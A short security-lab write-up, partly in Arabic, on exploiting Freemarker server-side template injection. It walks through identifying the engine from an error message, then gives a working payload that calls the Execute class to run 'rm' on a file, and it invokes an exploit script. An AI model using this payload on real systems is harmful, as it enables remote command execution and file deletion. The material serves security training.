# Server-side template injection using documentation

## 1. Lab overview

تسمح وظيفة تحرير وصف المنتج بحفظ قالب Freemarker. يكشف الخطأ الناتج عن تعبير غير صالح محرك القالب، ثم توضح وثائق Freemarker خطر `new()`.

## 2. Objective

استغلال Freemarker عبر توثيقه لحذف الملف `/home/carlos/morale.txt`.

## 3. Walkthrough

أدخل `${foobar}` في وصف المنتج؛ رسالة الخطأ تشير إلى Freemarker.

![تحديد المحرك](img/1.png)

يوضح توثيق `new()` أن `freemarker.template.utility.Execute` يطبق `TemplateModel` ويمكنه تنفيذ أوامر النظام.

![تحديد الكائن القابل للتنفيذ](img/2.png)

استخدم `<#assign ex="freemarker.template.utility.Execute"?new()> ${ ex("rm /home/carlos/morale.txt") }` في القالب.

![الحمولة النهائية](img/3.png)

Use the following lab-specific payload in the indicated parameter or template:

```text
<#assign ex="freemarker.template.utility.Execute"?new()> ${ ex("rm /home/carlos/morale.txt") }
```

## 4. Python script

`exploit.py` submits the lab-specific payload. It was not executed during repository maintenance.

```bash
python3 exploit.py --host https://YOUR-LAB-ID.web-security-academy.net --template-path https://YOUR-LAB-ID.web-security-academy.net/YOUR_TEMPLATE_ENDPOINT
```
